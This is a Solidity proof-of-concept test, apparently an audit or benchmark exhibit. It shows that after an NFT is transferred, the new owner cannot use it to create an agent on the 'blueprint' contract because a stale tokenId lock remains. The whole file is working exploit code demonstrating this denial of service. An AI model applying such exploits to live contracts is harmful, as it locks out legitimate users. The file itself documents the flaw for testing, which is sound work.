// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);

        nft.mint(alice, 123);
        nft.mint(bob, 456);

        bytes32 bobProj1 = keccak256("bob-proj-1");
        vm.prank(bob);
        bool okBefore = _probe(
            "createAgentWithNFT",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                bobProj1,
                "prop-before",
                address(0),
                "url",
                456
            )
        );
        assertTrue(okBefore, "legit create before attack failed");

        bytes32 aliceProj = keccak256("alice-proj");
        vm.prank(alice);
        blueprint.createAgentWithNFT(aliceProj, "prop-alice", address(0), "url", 123);

        // MockERC721.transferFrom is a no-op, so minting to Bob simulates the transfer.
        nft.mint(bob, 123);

        bytes32 bobProj2 = keccak256("bob-proj-2");
        vm.prank(bob);
        bool okAfter = _probe(
            "createAgentWithNFT",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                bobProj2,
                "prop-after",
                address(0),
                "url",
                123
            )
        );
        assertFalse(okAfter, "new owner should be blocked by stale tokenId lock");
    }
}
